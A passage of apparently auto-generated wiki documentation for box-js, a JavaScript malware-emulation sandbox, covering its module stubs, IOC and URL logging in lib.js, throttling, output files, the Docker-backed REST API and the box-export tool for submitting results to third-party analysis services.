The `child_process` override maps standard process execution functions to internal stubs [require_override.js:9-14]():
- `execSync` and `exec` are mapped to `_execSync`.
- `spawn` is mapped to `_spawn`.
- `fork` is mapped to `_fork`.

### File System Operations (`fs`)
The `fs` module overrides target synchronous file system modifications to prevent host pollution [require_override.js:37-42]():
- `writeFileSync` is mapped to `_writeFileSync`.
- `mkdirSync` is mapped to `_mkdirSync`.
- `existsSync` is mapped to `_existsSync`.
- `statSync` is mapped to `_statSync`.

**Sources:**
- `require_override.js:9-14`
- `require_override.js:37-42`

---

## 3. Network and Protocol Stubs

To capture command-and-control (C2) communication attempts without risking live network traffic, network-related modules and clients are stubbed out.

| Module | Overridden Methods / Exports | Implementation Reference |
| :--- | :--- | :--- |
| `http` | `_http` handler bindings | `require_override.js:15` |
| `net` | `createConnection`, `Socket`, `createServer` | `require_override.js:16-20` |
| `axios` | `post`, `get` | `require_override.js:24-27` |
| `socket.io-client` | `_io_client` wrapper | `require_override.js:23` |
| `request` | Empty stub object | `require_override.js:21-22` |

**Sources:**
- `require_override.js:15-27`

---

## 4. Global API and Browser Environment Stubs (`boilerplate.js`)

In addition to CommonJS module overrides, `boilerplate.js` injects browser and utility globals into the global execution context. Because `box-js` executes synchronously, asynchronous browser APIs like `Blob` are adapted into synchronous equivalents.

```mermaid
graph TD
    A["GlobalRuntimeEnvironment"] --> B["BlobConstructor"]
    A --> C["decodeURIComponent"]
    A --> D["EnumeratorAndVBArray"]
    
    B --> E["ParseRawData"]
    E --> F["FlattenByteArraysAndStrings"]
    F --> G["BuildSynchronousDataString"]
    
    C --> H["CheckURLsAndBase64"]
    H --> I["LogIOCAndDecodedArtifacts"]

    subgraph CodeSpace ["Code Entity Space"]
        B["Blob boilerplate.js:132"]
        C["decodeURIComponent boilerplate.js:18"]
        D["Enumerator boilerplate.js:169"]
    end
```
*Diagram 2: Processing pipeline for global environment stubs in `boilerplate.js`.*

### Synchronous `Blob` Implementation
Because real browser `Blob` operations are asynchronous whereas `box-js` runs entirely synchronously, `Blob` is stubbed as a synchronous class [boilerplate.js:128-132](). 
- The constructor accepts `data` and `type`, flattening nested arrays, `Uint8Array` instances, and strings into a unified byte sequence [boilerplate.js:133-155]().
- Implements `toString()`, `charAt()`, and attaches itself to `Object.prototype.Blob` [boilerplate.js:157-166]().

### URL and Base64 Decoding Interception
`decodeURIComponent` is wrapped to inspect decoded payloads for URLs and Base64-encoded blobs [boilerplate.js:14-57](). Whenever a script decodes content containing strings matching HTTP URLs or large Base64 blocks, the wrapper logs an Indicator of Compromise (IOC) via `logIOC()` and `logUrl()` [boilerplate.js:28-33, 48-49]().

### Collections and Helpers (`Enumerator`, `VBArray`, `btoa`)
- **`Enumerator`**: Implements collection traversal methods including `atEnd()`, `moveNext()`, and `item()` [boilerplate.js:169-187]().
- **`VBArray`**: Provides safe handling of safe arrays via `getItem(index)` [boilerplate.js:194-202]().
- **`btoa`**: Wraps Node's `Buffer` API to encode binary strings into Base64 format [boilerplate.js:208-211]().

**Sources:**
- `boilerplate.js:1-211`

---

# Page: Instrumentation and Artifacts

# Instrumentation and Artifacts

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [lib.js](lib.js)

</details>



## Purpose and Scope

The Instrumentation and Artifacts subsystem of `box-js` is responsible for recording execution events, capturing Indicators of Compromise (IOCs), managing file system and network interactions, throttling runaway behaviors, and serializing analysis outputs to disk. During the emulation of malicious scripts, every significant action—such as variable modification, file creation, command execution, or network requests—passes through core logging and tracking utilities defined in `lib.js`.

This is a parent page providing a high-level architectural overview. Detailed implementations of core utilities and artifact formats are documented in the child pages:
- For logging levels, error handlers, proxies, and throttling mechanisms, see [lib.js Core Utilities](#5.1).
- For IOC logging, hashing, file-type detection, and JSON schema structures, see [IOCs, Resources and Snippets](#5.2).

---

## Architectural Overview of Instrumentation

When a sample executes inside the sandbox, the analysis environment continuously emits telemetry. The core engine uses centralized helper functions to log text messages, track URLs, and record code snippets. 

The following diagram maps the conceptual instrumentation actions (Natural Language Space) to their corresponding implementation symbols in `lib.js` (Code Entity Space).

```mermaid
graph TD
    subgraph "Natural Language Space"
        A["Log Message"] --> B["Capture IOC"]
        B --> C["Track Network URL"]
        C --> D["Record Code Snippet"]
        D --> E["Property Case-Insensitive Proxy"]
    end

    subgraph "Code Entity Space [lib.js]"
        F["log(tag, text, toFile, toStdout)"]
        G["logIOC(type, value, description)"]
        H["logUrl(method, url)"]
        I["logfilename, logContent, content"]
        J["noCasePropObj(obj)"]
    end

    A --> F
    B --> G
    C --> H
    D --> I
    E --> J
```
**Sources:** `[lib.js:52-110]`, `[lib.js:150-227]()`

---

## Core Utilities in `lib.js`

The `lib.js` module provides foundational utilities used across the entire `box-js` codebase. These include configurable logging tiers (`debug`, `verb`, `info`, `warn`, `error`), execution termination handlers (`kill`), and JavaScript Proxy wrappers (`noCasePropObj`) that ensure Windows COM and scripting objects behave case-insensitively. It also incorporates protection mechanisms against infinite loops and log spamming via write-throttling and command-throttling limits.

For a comprehensive breakdown of logging levels, the `kill()` behavior (`[lib.js:58-64]()`), proxy handlers (`[lib.js:150-227]()`), throttling variables (`[lib.js:124-148]()`), and download modes, see [lib.js Core Utilities](#5.1).

**Sources:** `[lib.js:58-227]()`

---

## IOCs, Resources, and Output Artifacts

As analysis progresses, `box-js` compiles collected evidence into structured JSON artifacts and log files within the designated results directory. The instrumentation layer writes these files incrementally to prevent data loss if a script terminates prematurely or triggers a timeout.

The serialization pipeline converts runtime memory structures into persisted output files:

```mermaid
graph TD
    subgraph "Runtime Collection"
        A[logIOC] --> B[IOC.json]
        C[logUrl] --> D[urls.json & active_urls.json]
        E[logResource] --> F[resources.json & Binary Files]
        G[logSnippet] --> H[snippets.json & Source Files]
        I[log] --> J[analysis.log]
    end

    subgraph "Output Directory"
        B
        D
        F
        H
        J
    end
```
**Sources:** `[lib.js:52-120]()`

For detailed information regarding hash generation algorithms (`[lib.js:93-95]()`), file type identification, promotion logic for `active_urls.json`, and output file schemas, see [IOCs, Resources and Snippets](#5.2).

**Sources:** `[lib.js:52-120]()`

---

# Page: lib.js Core Utilities

# lib.js Core Utilities

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [lib.js](lib.js)

</details>



## Purpose and Scope

The `lib.js` module serves as the foundational utility layer for the box-js execution engine (`[lib.js:1-228]()`). It provides cross-cutting services required across the sandbox runtime, including structured logging with configurable verbosity levels, execution termination guards (`kill`), case-insensitive property access proxies for COM/ActiveX objects (`noCasePropObj`), resource and command throttling mechanisms, and artifact/IOC logging utilities (`[lib.js:52-120](), [lib.js:134-148](), [lib.js:150-227]()`). 

---

## 1. Logging and Artifact Infrastructure

The logging subsystem standardizes how emulation events, debug traces, and Indicators of Compromise (IOCs) are recorded (`[lib.js:66-120]()`). The core `log(tag, text, toFile, toStdout)` function evaluates the active logging level against a predefined severity hierarchy (`[lib.js:66-91]()`).

### Logging Levels and Routing
Severity levels are mapped numerically in `lib.js`:
- `debug`: `0` (`[lib.js:69]()`)
- `verb`: `1` (`[lib.js:70]()`)
- `info`: `2` (`[lib.js:71]()`)
- `warn`: `3` (`[lib.js:72]()`)
- `error`: `4` (`[lib.js:73]()`)

Messages are filtered based on `argv.loglevel`. When the `debug` level is active, messages are unconditionally mirrored to both standard output (`console.log`) and `analysis.log` (`[lib.js:87-90]()`).

### Artifact Recording Functions
- `logIOC(type, value, description)`: Logs an indicator of compromise, appends it to the internal `IOC` array, and synchronizes `IOC.json` to disk (`[lib.js:99-103]()`).
- `logUrl(method, url)`: Tracks HTTP requests/URLs, updates `latestUrl`, and writes `urls.json` (`[lib.js:105-110]()`).
- `logEnvVar(varName, varVal)`: Truncates environment variable values exceeding 200 characters and saves them to `env_vars.json` (`[lib.js:113-120]()`).
- `simpleStringify(object)`: A helper that serializes complex objects to JSON while safely detecting and replacing circular references with `'###_Circular_###'` (`[lib.js:21-50]()`).

```mermaid
graph TD
    A["log(tag, text)"] --> B{"Check loglevel"}
    B -->|Level permitted| C["Format message [tag] text"]
    C --> D{"toStdout or debug?"}
    D -->|Yes| E["console.log(message)"]
    C --> F{"toFile or debug?"}
    F -->|Yes| G["fs.appendFileSync(analysis.log)"]
    
    H["logIOC() / logUrl()"] --> I["Update internal state array"]
    I --> J["simpleStringify()"]
    J --> K["fs.writeFileSync(IOC.json / urls.json)"]

    sub5[Sources]
    style sub5 fill:none,stroke:none
    sub5 -.->|Informational| L["[lib.js:21-120]()"]
```

Sources: `[lib.js:21-120]()`

---

## 2. Error Handling and Execution Termination

To control sandbox flow when critical failures or malicious evasion techniques are detected, `lib.js` provides the `kill(message)` function (`[lib.js:58-64]()`).

```mermaid
graph TD
    A["kill(message)"] --> B{"argv['no-kill'] enabled?"}
    B -->|True| C["throw new Error(message)"]
    B -->|False| D["console.trace(message)"]
    D --> E["console.log('Exiting...')"]
    E --> F["process.exit(0)"]

    subSources[Sources]
    style subSources fill:none,stroke:none
    subSources -.->|Informational| G["[lib.js:58-64]()"]
```

- ** `--no-kill` Flag**: If configured, `kill()` throws a standard JavaScript `Error` instead of terminating the process, allowing test suites or specialized runners to catch and inspect failures (`[lib.js:59-60]()`).
- **Normal Termination**: Prints a stack trace via `console.trace()` and gracefully exits via `process.exit(0)` (`[lib.js:61-63]()`).

Sources: `[lib.js:58-64]()`

---

## 3. Case-Insensitive Property Proxy (`noCasePropObj`)

JScript and VBScript COM/ActiveX objects are case-insensitive, whereas JavaScript is strictly case-sensitive. The `noCasePropObj(obj)` utility wraps objects in a JavaScript `Proxy` to normalize all property keys to uppercase, ensuring transparent case-insensitive access (`[lib.js:150-227]()`).

### Implementation Details
- **Proxy Handler Traps**: Intercepts `get`, `set`, and `deleteProperty` operations (`[lib.js:152-194]()`). Keys are converted via `.toUpperCase()` before interacting with the underlying target object (`[lib.js:159](), [lib.js:171](), [lib.js:184]()`).
- **Recursive Wrapping**: The `checkAtomic(value)` helper recursively wraps nested objects in new `noCasePropObj` instances, while leaving primitive values untouched (`[lib.js:195-200]()`).
- **Array Support**: If passed an array, it iterates through rows, wrapping object elements appropriately (`[lib.js:219-225]()`).

```mermaid
graph TD
    A["Caller accesses property key"] --> B["noCasePropObj(obj) Proxy Handler"]
    B --> C["Convert key to uppercase: uKey = key.toUpperCase()"]
    C --> D{"Trap Type"}
    D -->|get| E["Return target[uKey]"]
    D -->|set| F["Set target[uKey] = value"]
    D -->|deleteProperty| G["Delete target[uKey]"]
    
    subSources[Sources]
    style subSources fill:none,stroke:none
    subSources -.->|Informational| H["[lib.js:150-227]()"]
```

Sources: `[lib.js:150-227]()`

---

## 4. Throttling and Resource Control

To prevent malicious or poorly written scripts from flooding logs, exhausting memory, or entering infinite loops that spam filesystem writes or shell commands, `lib.js` implements configurable throttling guards (`[lib.js:122-148]()`).

### File Write Throttling
- **`MAXWRITES`**: Limits the number of times a single file path can be written to (`10` max) to avoid log spam (`[lib.js:124-125]()`).
- **`MAXBYTES`**: Restricts resource byte accumulation to `10MB` (`1e+6 * 10`) per resource (`[lib.js:128]()`).
- **`throttleFileWrites(val)`**: Global toggle for enabling or disabling file write throttling (`[lib.js:134-136]()`).

### Command Throttling
- **`maxCommands`**: Hard limit of `5000` emulated shell commands (`[lib.js:141]()`).
- **`maxPrefixCommands`**: Limit of `500` commands sharing the same prefix (`[lib.js:142]()`).
- **`throttleCommands(val)`**: Global toggle for enabling or disabling command execution throttling (`[lib.js:145-148]()`).

Sources: `[lib.js:122-148]()`

---

# Page: IOCs, Resources and Snippets

# IOCs, Resources and Snippets

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [lib.js](lib.js)

</details>



## Purpose and Scope
This page documents the instrumentation and artifact generation subsystem of `box-js`, centered around `lib.js`. It covers the core logging primitives (`logIOC`, `logUrl`, `logSnippet`, `logJS`, and resource logging), cryptographic hashing (`hash`), file-type detection, the handling and promotion of network indicators into `active_urls.json`, and the specific JSON/log output file formats produced within analysis results directories.

---

## Core Logging and Artifact Primitives

The core logging and tracking functions reside in `lib.js`, providing global mechanisms for capturing sample behavior during sandbox execution. These functions serialize state changes directly to disk inside the designated results directory.

### `logIOC`
The `logIOC` function records suspicious behaviors—such as registry manipulations, dropped files, or network calls—into an in-memory array (`IOC`) and immediately flushes them to `IOC.json` using `simpleStringify` [lib.js:99-103]().

### `logUrl`
The `logUrl` function tracks HTTP/HTTPS endpoints contacted during emulation. It prevents duplicate entries, updates the `latestUrl` reference, and persists the complete list to `urls.json` [lib.js:105-110]().

### `logSnippet`
The `logSnippet` function captures dynamic code fragments, eval payloads, or shell commands executed by the sample, writing individual snippet files alongside `snippets.json` [lib.js:52-56]().

```mermaid
graph TD
    A["EmulatedSample"] -->|Calls| B["logIOC"]
    A -->|Calls| C["logUrl"]
    A -->|Calls| D["logSnippet"]
    B -->|Writes| E["IOC.json"]
    C -->|Writes| F["urls.json"]
    D -->|Writes| G["snippets.json"]
    D -->|Writes| H["SnippetFiles"]

    subgraph CodeEntitySpace ["Code Entity Space (lib.js)"]
        B
        C
        D
        E
        F
        G
    end

    classDef default fill:none,stroke:black,stroke-width:1px;
```
*Sources: [lib.js:52-110]()*

---

## Hashing and File-Type Detection

To identify dropped files and payloads written via `ADODB.Stream` or `FileSystemObject`, `box-js` utilizes cryptographic hashing and stream inspection.

### Cryptographic Hashing (`hash`)
The `hash` utility leverages Node.js's `crypto` module to generate checksums (such as MD5, SHA-256) for resources and dropped files [lib.js:93-95]():

```javascript
function hash(algo, string) {
    return crypto.createHash(algo).update(string).digest("hex");
}
```[lib.js:93-95]()

### File-Type Detection and Resource Management
Emulated filesystem components and stream writers inspect binary contents to determine file types. Dropped files are assigned unique identifiers via `uuid.v4` (`getUUID`) [lib.js:97-97]() and stored in the results folder alongside metadata recorded in `resources.json`.

```mermaid
graph TD
    A["StreamOrFileWriter"] -->|DataPayload| B["hash"]
    A -->|Payload| C["getUUID"]
    B -->|Checksum| D["resources.json"]
    C -->|Filename| E["UUIDFileOnDisk"]

    subgraph CodeEntitySpace ["Code Entity Space (lib.js)"]
        B
        C
        D
    end

    classDef default fill:none,stroke:black,stroke-width:1px;
```
*Sources: [lib.js:93-98]()*

---

## Active URLs Promotion (`active_urls.json`)

While `urls.json` captures every URL requested during sandbox execution, `active_urls.json` isolates endpoints identified as primary distributors of active payloads or malicious binaries. 

```mermaid
graph TD
    A["HTTPClientRequest"] -->|URLRequested| B["logUrl"]
    B -->|AppendsTo| C["urls.json"]
    A -->|PayloadDropped| D["PromoteToActive"]
    D -->|AppendsTo| E["active_urls.json"]

    subgraph CodeEntitySpace ["Code Entity Space (lib.js & Execution Pipeline)"]
        B
        C
        E
    end

    classDef default fill:none,stroke:black,stroke-width:1px;
```
*Sources: [README.md:38-39](), [lib.js:105-110]()*

---

## Output File Formats

When an analysis concludes, `box-js` generates a structured results directory (`<sample>.results/`) containing specific artifact formats [README.md:33-41]():

| File Name | Format | Description |
|---|---|---|
| `analysis.log` | Plain Text | Chronological log of emulation messages and debugging output [README.md:35](), [lib.js:90-90]() |
| `IOC.json` | JSON Array | List of recorded Indicators of Compromise (type, value, description) [README.md:41](), [lib.js:101-102]() |
| `urls.json` | JSON Array | List of all unique URLs contacted during emulation [README.md:38](), [lib.js:108-109]() |
| `active_urls.json` | JSON Array | Subset of URLs associated with active payload drops or downloads [README.md:39]() |
| `resources.json` | JSON Object | Metadata, file types, and hashes for ADODB streams and files written to disk [README.md:40]() |
| `snippets.json` | JSON Dictionary | Mapping of filename identifiers to captured dynamic code snippets [README.md:37](), [lib.js:53-55]() |
| `<UUID>` | Binary / Text | Individual resource files written by the sample (referenced in `resources.json`) [README.md:36]() |

*Sources: [README.md:33-41](), [lib.js:52-110]()*

---

# Page: Integrations, Tooling and Development

# Integrations, Tooling and Development

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [integrations/README.md](integrations/README.md)
- [integrations/api/Dockerfile](integrations/api/Dockerfile)
- [integrations/api/api.js](integrations/api/api.js)
- [integrations/docker/Dockerfile](integrations/docker/Dockerfile)
- [test/test.js](test/test.js)

</details>



This page provides a high-level overview of external integrations, containerized sandboxing, REST API orchestration, third-party export tooling, and the development and testing infrastructure used across the `box-js` codebase. 

For detailed information on specific subsystems, refer to the child pages:
- [REST API and Docker Sandboxing](#6.1)
- [box-export and Third-Party Services](#6.2)
- [Testing, Linting and CI](#6.3)

---

## 6.1 REST API and Docker Sandboxing

To ensure safe and isolated execution of untrusted JavaScript and JScript samples, `box-js` supports running analysis pipelines inside temporary containerized environments using Docker [integrations/README.md:11-14](). A REST API server (`integrations/api/api.js`) provides endpoints for job queueing, concurrency control, and sample upload management [integrations/README.md:48-65]().

The integration layer coordinates incoming payloads, spawns isolated container instances (`integrations/docker/Dockerfile`), and communicates execution results back via structured server error codes (`server_err`) and exit statuses [integrations/README.md:34-47, integrations/README.md:70-78]().

```mermaid
graph TD
    Client["Client Request"] -->|POST /sample| API["integrations/api/api.js"]
    API -->|Queue Task| Q["Queue (queue)"]
    Q -->|Spawn Container| Docker["Docker Sandbox (integrations/docker/Dockerfile)"]
    Docker -->|Execute| BoxJS["box-js CLI"]
    BoxJS -->|Write Results| Storage["Output Directory (/samples)"]
    API -->|GET /sample/{id}| Storage
    
    classDef default stroke:#000,fill:none;
```
*Diagram 1: REST API and Docker execution pipeline mapping API requests to containerized worker tasks.*

Sources: `integrations/README.md:1-79()`, `integrations/api/api.js:1-53()`, `integrations/docker/Dockerfile:1-8()`

For full endpoint documentation, payload schemas, concurrency management, and error code definitions, see [REST API and Docker Sandboxing](#6.1).

---

## 6.2 box-export and Third-Party Services

Beyond local execution and container sandboxing, `box-js` provides export capabilities to forward analysis artifacts, logs, and indicators of compromise (IOCs) to external threat intelligence platforms and automated analysis sandboxes such as Cuckoo, Malwr, and VirusTotal [integrations/README.md:3-5](). 

Export behaviors are governed through configuration flags defined in `flags.json` and executed via the export utility scripts [integrations/README.md:3-5]().

```mermaid
graph LR
    Analysis["box-js Analysis Results"] -->|Export Flag| ExportScript["integrations/export/export.js"]
    ExportScript -->|Submit Payload| Cuckoo["Cuckoo Sandbox"]
    ExportScript -->|Submit Payload| Malwr["Malwr Service"]
    ExportScript -->|Submit Payload| VT["VirusTotal API"]

    classDef default stroke:#000,fill:none;
```
*Diagram 2: Artifact export flow routing analysis data to third-party services via export tooling.*

Sources: `integrations/README.md:3-5()`

For implementation details on third-party API submissions, authentication configurations, and export flags, see [box-export and Third-Party Services](#6.2).

---

## 6.3 Testing, Linting and CI

The development workflow relies on automated testing suites, code linting, and continuous integration pipelines to maintain code quality across releases. Unit and integration tests are implemented using Mocha (`test/test.js`) to validate command-line execution, executable bundling in `package.json`, and core runner behavior [test/test.js:1-40]().

Continuous integration checks ensure that contributions adhere to style guidelines and pass regression tests before merging.

```mermaid
graph TD
    CodeCommit["Code Commit"] -->|Trigger| TravisCI[".travis.yml CI Pipeline"]
    TravisCI -->|Run Linter| ESLint["ESLint Config"]
    TravisCI -->|Execute Tests| Mocha["Mocha Runner (test/test.js)"]
    Mocha -->|Validate Binaries| Package["package.json"]

    classDef default stroke:#000,fill:none;
```
*Diagram 3: Testing and CI pipeline structure verifying test suites and linting rules.*

Sources: `test/test.js:1-40()`

For details on test cases, linting configurations, and release workflows, see [Testing, Linting and CI](#6.3).

---

# Page: REST API and Docker Sandboxing

# REST API and Docker Sandboxing

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [integrations/README.md](integrations/README.md)
- [integrations/api/Dockerfile](integrations/api/Dockerfile)
- [integrations/api/api.js](integrations/api/api.js)
- [integrations/api/swagger.yaml](integrations/api/swagger.yaml)
- [integrations/docker/Dockerfile](integrations/docker/Dockerfile)

</details>



## Purpose and Scope
This page details the integration layer of `box-js`, focusing on containerized sandboxing via Docker and the REST API server implemented in `integrations/api/api.js`. It covers the API endpoints, concurrency management, container execution flows, OpenAPI specifications (`integrations/api/swagger.yaml`), sample lifecycles, exit codes, and server error codes.

Sources:
- `integrations/README.md:1-79` [integrations/README.md:1-78]()
- `integrations/api/api.js:1-241` [integrations/api/api.js:1-241]()

---

## Docker Containerization and Isolation
To guarantee isolation when analyzing untrusted JavaScript and JScript samples, `box-js` can be executed within transient Docker containers. The repository provides two Dockerfile configurations: one for standalone container runs and another tailored for the API backend service.

The base container specification is defined in `integrations/docker/Dockerfile` [integrations/docker/Dockerfile:1-7](). It uses a Node 8 Alpine base image, installs system utilities (`file`, `gcc`, `m4`), compiles necessary dependencies, and installs `box-js` globally.

```mermaid
graph TD
    sub5["Host System"] -->|"docker run --volume"| sub6["Docker Container /samples"]
    sub6 -->|"box-js /samples"| sub7["Analysis Engine"]
    sub7 -->|"Outputs"| sub6

    classDef default fill:none,stroke:#000,stroke-width:1px;
```
*Figure: Docker Volume Mounting and Execution Flow*

Sources:
- `integrations/docker/Dockerfile:1-8` [integrations/docker/Dockerfile:1-7]()
- `integrations/api/Dockerfile:1-11` [integrations/api/Dockerfile:1-10]()
- `integrations/README.md:11-32` [integrations/README.md:11-32]()

---

## REST API Architecture and Endpoints
The REST API server is built using Express (`integrations/api/api.js`) and relies on `express-fileupload` to process multipart sample uploads and `body-parser` for JSON/URL-encoded payloads [integrations/api/api.js:3-23](). 

### Core Endpoints Table

| Method & Route | Code Reference | Description |
|---|---|---|
| `GET /concurrency` | [integrations/api/api.js:58-58]() | Returns the maximum number of concurrent analyses. |
| `POST /concurrency` | [integrations/api/api.js:67-70]() | Updates the concurrency limit via body parameter `value`. |
| `GET /debug/connectivity` | [integrations/api/api.js:76-79]() | Returns `{server_err: 0}` to verify server responsiveness. |
| `GET /debug/docker` | [integrations/api/api.js:86-118]() | Tests Docker availability by running the `hello-world` container. |
| `GET /sample/:id` | [integrations/api/api.js:129-148]() | Retrieves completion status and results for analysis UUID `id`. |
| `POST /sample` | [integrations/api/api.js:158-207]() | Accepts uploaded file `sample`, generates an UUID, and enqueues a Docker analysis task. |
| `DELETE /sample/:id` | [integrations/api/api.js:216-231]() | Deletes the folder corresponding to analysis UUID `id`. |
| `GET /sample/:id/raw/:filename` | [integrations/api/api.js:233-241]() | Returns raw artifacts (e.g., `analysis.log`) from the analysis folder. |

```mermaid
sequenceDiagram
    participant Client as "Client"
    participant API as "api.js ExpressApp"
    participant Queue as "queue Q"
    participant Docker as "DockerContainer"

    Client->>API: POST /sample (multipart file)
    API->>API: uuid() & mkdir()
    API->>Queue: q.push(analysisTask)
    API-->>Client: 200 OK {server_err: 0, analysisID}
    Queue->>Docker: spawn("docker", ["run", ...])
    Docker-->>Queue: Process completed (exit code)
    Queue->>API: .analysis-completed written
    Client->>API: GET /sample/{id}
    API-->>Client: 200 OK (reads .analysis-completed)
```
*Figure: API Request Handling and Queue Orchestration*

Sources:
- `integrations/api/api.js:1-241` [integrations/api/api.js:1-241]()

---

## Sample Lifecycle and Concurrency Queue
Analyses are coordinated using an asynchronous queue (`queue` module) instantiated in `integrations/api/api.js` [integrations/api/api.js:50-53](). The default concurrency is set to `os.cpus().length` [integrations/api/api.js:51-51]().

### Lifecycle Phases
1. **Upload & Staging**: The client issues a `POST /sample` request [integrations/api/api.js:158-174](). The server generates a unique UUID, creates an output directory via `lib.getOutputFolder(analysisID)` (pointing to `~/tmp-boxjs/box-js-<id>`) [integrations/api/api.js:11-167](), and saves the sample as `sample.js` [integrations/api/api.js:169-175]().
2. **Queue Execution**: The analysis task is pushed to `q` [integrations/api/api.js:181-181](). When scheduled, it spawns a Docker container mounting the output directory to `/samples` inside the container [integrations/api/api.js:183-190]().
3. **Completion**: Upon termination of the container process, the runner writes an `.analysis-completed` JSON file containing the exit `code`, `stderr`, and `server_err` status [integrations/api/api.js:198-202]().
4. **Retrieval & Cleanup**: Clients query `GET /sample/{id}` to fetch results [integrations/api/api.js:129-148](). Once finished, clients can call `DELETE /sample/{id}` to purge temporary resources [integrations/api/api.js:216-231]().

Sources:
- `integrations/api/api.js:1-241` [integrations/api/api.js:1-241]()

---

## API Specification (`swagger.yaml`)
The API routes are formally documented via an OpenAPI 3.0 specification located at `integrations/api/swagger.yaml` [integrations/api/swagger.yaml:1-210](). 

Key paths defined in the OpenAPI spec include:
* `/sample/{id}` (`GET`, `DELETE`) [integrations/api/swagger.yaml:8-43]()
* `/sample/{id}/urls` (`GET`) [integrations/api/swagger.yaml:64-92]()
* `/sample/{id}/resources` (`GET`) [integrations/api/swagger.yaml:93-135]()
* `/sample/{id}/snippets` (`GET`) [integrations/api/swagger.yaml:136-169]()
* `/sample/{id}/raw/{filename}` (`GET`) [integrations/api/swagger.yaml:170-197]()
* `/sample` (`POST`) [integrations/api/swagger.yaml:198-203]()
* `/concurrency` (`GET`) [integrations/api/swagger.yaml:204-210]()

Sources:
- `integrations/api/swagger.yaml:1-210` [integrations/api/swagger.yaml:1-210]()

---

## Error Codes and Server Status Codes
API responses and analysis execution outcomes utilize standardized numeric codes.

### Server Error Codes (`server_err`)
Every API response JSON includes a `server_err` field indicating operational status:
* `0`: No error [integrations/README.md:72-72]()
* `1`: Invalid ID (UUID format required) [integrations/README.md:73-73]()
* `2`: Folder not found [integrations/README.md:74-74]()
* `3`: File not found [integrations/README.md:75-75]()
* `4`: Analysis not yet ready [integrations/README.md:76-76]()
* `5`: No file given [integrations/README.md:77-77]()
* `99`: Other error (e.g., Docker environment failure) [integrations/README.md:78-78]()

### Analysis Exit Codes
When an analysis completes inside Docker, the process exit code reflects specific execution outcomes:
* `0`: Success [integrations/README.md:36-36]()
* `1`: Generic error [integrations/README.md:37-37]()
* `2`: Analysis timeout (requires higher `--timeout`) [integrations/README.md:38-39]()
* `3`: Rewriting error (retry with `--no-rewrite`) [integrations/README.md:40-41]()
* `4`: Parsing error / unsupported format (e.g., raw VBScript or JSE needing decoding) [integrations/README.md:42-43]()
* `5`: Unhandled shell fake-error (retry with `--no-shell-error`) [integrations/README.md:44-45]()
* `255`: No files or directories provided [integrations/README.md:46-46]()

Sources:
- `integrations/README.md:34-79` [integrations/README.md:34-78]()
- `integrations/api/api.js:98-117` [integrations/api/api.js:98-117]()

---

# Page: box-export and Third-Party Services

# box-export and Third-Party Services

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [emulator/processes.json](emulator/processes.json)
- [flags.json](flags.json)
- [integrations/export/export.js](integrations/export/export.js)

</details>



## Purpose and Scope
`box-export` is a companion utility located at `integrations/export/export.js` designed to bridge local `box-js` analysis results with external threat intelligence and sandbox platforms [integrations/export/export.js:1-40](). It takes one or more results directories generated during sample execution (e.g., `sample.js.results`), parses artifacts such as extracted URLs and resource files, and bulk-submits them to **Cuckoo Sandbox**, **Malwr**, and **VirusTotal** using configurable API keys, endpoints, and rate limiters [integrations/export/export.js:39-48, 168-197]().

Sources: [integrations/export/export.js:1-40](), [integrations/export/export.js:168-197]()

---

## CLI Bootstrap, Validation, and Rate Limiting

The execution begins by importing configuration flags specific to export from `argv.js` [integrations/export/export.js:2]() and verifying the presence of the system `curl` binary via `child_process.spawnSync` [integrations/export/export.js:8-13](). 

The utility walks through input paths recursively using `walk-sync` to discover valid `box-js` result directories containing artifact files such as `urls.json`, `resources.json`, or extracted payload files [integrations/export/export.js:6, 147-162]().

Depending on the flags set via `flags.json`, `export.js` configures service credentials and rate limiters using the `limiter` package [integrations/export/export.js:5-7, 168-197]().

```mermaid
graph TD
    CLI["node export.js flags and directories"] --> ArgParse["argv.js export parsing"]
    ArgParse --> BinCheck["lacksBinary curl check"]
    BinCheck --> Walk["walk-sync recursive folder scan"]
    Walk --> ValidFolders["Filter valid .results directories"]
    ValidFolders --> InitServices["Initialize Cuckoo / Malwr / VirusTotal Clients & RateLimiters"]
    
    style CLI fill:#fff,stroke:#333,stroke-width:2px
    style ArgParse fill:#fff,stroke:#333,stroke-width:2px
    style BinCheck fill:#fff,stroke:#333,stroke-width:2px
    style Walk fill:#fff,stroke:#333,stroke-width:2px
    style ValidFolders fill:#fff,stroke:#333,stroke-width:2px
    style InitServices fill:#fff,stroke:#333,stroke-width:2px
```
*Diagram 1: Initialization and Directory Discovery Pipeline*

Sources: [integrations/export/export.js:2-13](), [integrations/export/export.js:147-197]()

---

## Core Request Engine and Bulk Processing

`box-export` executes network interactions by spawning child processes running `curl` rather than relying on native Node HTTP libraries [integrations/export/export.js:90-115](). 

### Key Functions

*   `request(method, URL, params, files)`: Constructs `curl` command arguments for `GET` or `POST` requests, formatting URL query parameters or multipart form-data file uploads, then runs synchronously using `child_process.spawnSync("curl", args)` [integrations/export/export.js:90-115]().
*   `APISubmit(method, endpoint, params, files, limiter, cb)`: Wraps individual submissions with an optional `limiter` token bucket check before executing `request()` and invoking the progress callback `cb` [integrations/export/export.js:117-126]().
*   `bulkAPISubmit(...)`: Iterates over collections of items (URLs or files), calculates rate limit wait times, and triggers `APISubmit` iteratively while logging completion progress percentages [integrations/export/export.js:128-145]().

```mermaid
graph TD
    Bulk["bulkAPISubmit collection"] --> CheckLimiter{"Has limiter?"}
    CheckLimiter -- Yes --> Token["limiter.removeTokens 1, f"]
    CheckLimiter -- No --> Direct["Execute f()"]
    Token --> Req["request method, URL, params, files"]
    Direct --> Req
    Req --> Curl["child_process.spawnSync curl"]
    Curl --> Callback["Invoke progress callback & log status"]

    style Bulk fill:#fff,stroke:#333,stroke-width:2px
    style CheckLimiter fill:#fff,stroke:#333,stroke-width:2px
    style Token fill:#fff,stroke:#333,stroke-width:2px
    style Direct fill:#fff,stroke:#333,stroke-width:2px
    style Req fill:#fff,stroke:#333,stroke-width:2px
    style Curl fill:#fff,stroke:#333,stroke-width:2px
    style Callback fill:#fff,stroke:#333,stroke-width:2px
```
*Diagram 2: API Submission Flow via curl*

